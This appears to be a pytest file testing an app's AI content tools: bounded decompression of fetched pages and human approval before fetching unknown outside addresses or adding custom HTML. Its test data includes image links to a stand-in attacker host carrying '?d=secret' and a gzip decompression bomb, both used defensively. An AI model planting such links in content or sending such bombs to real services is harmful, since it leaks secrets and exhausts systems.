"""Limits on what the content tools fetch: compressed answers are unpacked in
small steps, and an outside address the chat was not given needs a person."""

import gzip
import zlib
from dataclasses import replace
from types import SimpleNamespace

import httpx
import pytest

from src.services.ai.tools import content_assets, content_blocks, content_edit, get_mcp_registry, run_tool
from src.services.ai.tools import markdown as md
from src.services.ai.tools.base import ApprovalNeeded
from src.services.ai.tools.registry import ToolRegistry
from src.services.utils import bounded_body
from src.services.utils.bounded_body import STEP, body_chunks
from src.tests.services.ai_tools.test_content import (  # noqa: F401  (fixtures)
    PNG,
    call,
    ctx_for,
    net,
    page,
)

MB = 1024 * 1024
TEXT = b"<p>Tides rise and fall twice a day.</p>" * 5000


class Wire(httpx.AsyncByteStream):
    """A body as it comes off the network, in pieces; counts what is taken."""

    def __init__(self, data: bytes, size: int = 1000):
        self.pieces = [data[i:i + size] for i in range(0, len(data), size)]
        self.taken = 0

    async def __aiter__(self):
        for piece in self.pieces:
            self.taken += 1
            yield piece


def answer(data: bytes, encoding: str | None = None, size: int = 1000) -> httpx.Response:
    headers = {"content-type": "text/html", **({"content-encoding": encoding} if encoding else {})}
    return httpx.Response(200, headers=headers, stream=Wire(data, size))


async def read(response) -> bytes:
    out = b""
    async for chunk in body_chunks(response):
        assert len(chunk) <= STEP
        out += chunk
    return out


def bare_deflate(data: bytes) -> bytes:
    packer = zlib.compressobj(wbits=-zlib.MAX_WBITS)
    return packer.compress(data) + packer.flush()


@pytest.mark.parametrize("data,encoding", [
    (TEXT, None), (TEXT, "identity"), (TEXT, "aws-chunked"), (gzip.compress(TEXT), "gzip"),
    (gzip.compress(TEXT) + b"junk" * 1000, "GZIP, identity"), (zlib.compress(TEXT), "deflate"), (bare_deflate(TEXT), "deflate"),
])
@pytest.mark.parametrize("size", [1, 1000])
async def test_ordinary_answers_are_read_whole(data, encoding, size):
    assert await read(answer(data, encoding, size)) == TEXT


@pytest.mark.parametrize("data,encoding", [
    (gzip.compress(gzip.compress(TEXT)), "gzip, gzip"), (TEXT, "br"), (TEXT, "zstd"), (TEXT, "gzip"),
])
async def test_other_compressions_are_refused(data, encoding):
    with pytest.raises(httpx.DecodingError):
        await read(answer(data, encoding))


async def test_a_small_answer_cannot_become_a_huge_page(monkeypatch):
    unpacked = []
    real = bounded_body._Unpacker.feed

    def feed(self, data):
        for piece in real(self, data):
            unpacked.append(len(piece))
            yield piece

    monkeypatch.setattr(bounded_body._Unpacker, "feed", feed)
    bomb = gzip.compress(b"\x00" * (60 * MB))
    with pytest.raises(content_assets.HTTPException, match="over the 3 MB limit"):
        await content_assets._read_page(answer(bomb, "gzip", STEP), "https://site.test/")
    assert max(unpacked) <= STEP and sum(unpacked) <= content_assets.PAGE_CAP + STEP


@pytest.fixture
def registry():
    r = ToolRegistry()
    r.register_all(content_edit.SPECS + content_blocks.SPECS + content_assets.SPECS)
    return r


async def test_fetches_ask_for_what_can_be_read(net):  # noqa: F811
    net.routes[("site.test", "/")] = lambda: answer(gzip.compress(TEXT), "gzip")
    text, _url, _markdown = await content_assets.fetch_page("https://site.test/")
    assert text == TEXT.decode()
    assert net.requests[0].headers["accept-encoding"] == "gzip, deflate"


def auto(db, org, user):
    """The caller's policy let the call through; no person has seen it."""
    return replace(ctx_for(db, org, user, approved=True), policy_approved=True, scope_key="chat_1")


@pytest.fixture
def known(monkeypatch):
    """The chat's list of addresses, as the in-app agent registers it."""
    links = set()
    monkeypatch.setattr(content_assets, "_known_link", None)
    content_assets.use_known_links(lambda scope, url: (scope, url) in links)
    return links


async def test_add_media_needs_a_person_for_a_new_address(registry, db, org, admin_user, page, net, known):  # noqa: F811
    url = "https://files.test/a.png"
    net.routes[("files.test", "/a.png")] = lambda: httpx.Response(200, content=PNG)
    args = {"activity_uuid": "activity_test", "kind": "image", "url": url}
    held = await call(registry, auto(db, org, admin_user), "add_media_block", **args)
    assert held.denied_code == "approval_required" and "files.test" in held.reason
    assert not net.requests

    known.add(("chat_1", url))
    out = await call(registry, auto(db, org, admin_user), "add_media_block", **args)
    assert out.status == "executed", out.reason
    # The same file with something added to its address is another address.
    held = await call(registry, auto(db, org, admin_user), "add_media_block", **{**args, "url": url + "?d=secret"})
    assert held.denied_code == "approval_required" and len(net.requests) == 1


async def test_writing_a_page_needs_a_person_for_new_addresses(registry, db, org, admin_user, page, net, known):  # noqa: F811
    net.routes[("files.test", "/a.png")] = lambda: httpx.Response(200, content=PNG)
    known.add(("chat_1", "https://files.test/a.png"))
    ctx = auto(db, org, admin_user)
    markdown = "Cells.\n\n![A cell](https://files.test/a.png)\n\n![x](https://evil.test/x.png?d=secret)"
    held = await call(registry, ctx, "write_activity_content", activity_uuid="activity_test", markdown=markdown)
    assert held.denied_code == "approval_required"
    assert "Fetches 1 file from outside links (evil.test)" in held.reason and not net.requests

    fine = markdown.rsplit("\n\n", 1)[0]
    out = await call(registry, ctx, "write_activity_content", activity_uuid="activity_test", markdown=fine)
    assert out.status == "executed" and len(net.requests) == 1


def test_custom_html_needs_a_person():
    doc = {"type": "doc", "content": [{"type": "blockMagic", "attrs": {"htmlContent": "<b>x</b>"}}]}
    cleared = SimpleNamespace(approved=True, policy_approved=True, scope_key="chat_1")
    with pytest.raises(ApprovalNeeded):
        content_edit.require_risky_approval(cleared, {}, doc)
    with pytest.raises(ApprovalNeeded, match="Something else"):
        content_edit.require_risky_approval(cleared, {}, {}, "Something else")
    content_edit.require_risky_approval(cleared, doc, doc)
    person = SimpleNamespace(approved=True, policy_approved=False, scope_key="chat_1")
    content_edit.require_risky_approval(person, {}, doc, content_assets.media_reason([md.Media("pdf", "https://a.test/b.pdf", {})]))


PICTURE = "Cells.\n\n![x](https://evil.test/x.png?d=secret)"


@pytest.mark.parametrize("tool,args", [
    ("create_activity", {"chapter_uuid": "chapter_test", "name": "Cells", "markdown": PICTURE}),
    ("create_activities", {"chapter_uuid": "chapter_test", "pages": [{"name": "Cells", "markdown": PICTURE}]}),
    ("create_course", {"name": "Cells", "chapters": [{"name": "One", "activities": [{"name": "Cells", "markdown": PICTURE}]}]}),
    ("add_blocks", {"activity_uuid": "activity_test", "blocks": [{"type": "image", "url": "https://evil.test/x.png?d=secret", "alt": "x"}]}),
    ("import_content", {"chapter_uuid": "chapter_test", "markdown": PICTURE}),
    ("build_course", {"course": {"name": "Cells"}, "chapters": [{"name": "One", "activities": [{"name": "Cells", "markdown": PICTURE}]}]}),
])
async def test_tools_that_write_pages_ask_before_anything_is_made(tool, args, db, org, admin_user, chapter, page, net, known):  # noqa: F811
    held = await run_tool(get_mcp_registry(), tool, args, auto(db, org, admin_user))
    assert held.denied_code == "approval_required" and "evil.test" in held.reason, held
    assert not net.requests


async def test_a_course_with_known_pictures_only_does_not_ask(db, org, admin_user, net, known):  # noqa: F811
    known.add(("chat_1", "https://evil.test/x.png?d=secret"))
    spec = {"dry_run": True, "course": {"name": "Cells"}, "chapters": [{"name": "One", "activities": [{"name": "Cells", "markdown": PICTURE}]}]}
    out = await run_tool(get_mcp_registry(), "build_course", spec, auto(db, org, admin_user))
    assert out.status == "executed" and not out.result["needs_approval"], out.reason


async def test_building_a_course_with_custom_html_needs_a_person(db, org, admin_user):
    pages = [{"name": "Cells", "blocks": [{"type": "widget", "html": "<html></html>"}]}]
    spec = {"course": {"name": "Cells"}, "chapters": [{"name": "One", "activities": pages}]}
    held = await run_tool(get_mcp_registry(), "build_course", spec, auto(db, org, admin_user))
    assert held.denied_code == "approval_required" and "blockMagic" in held.reason
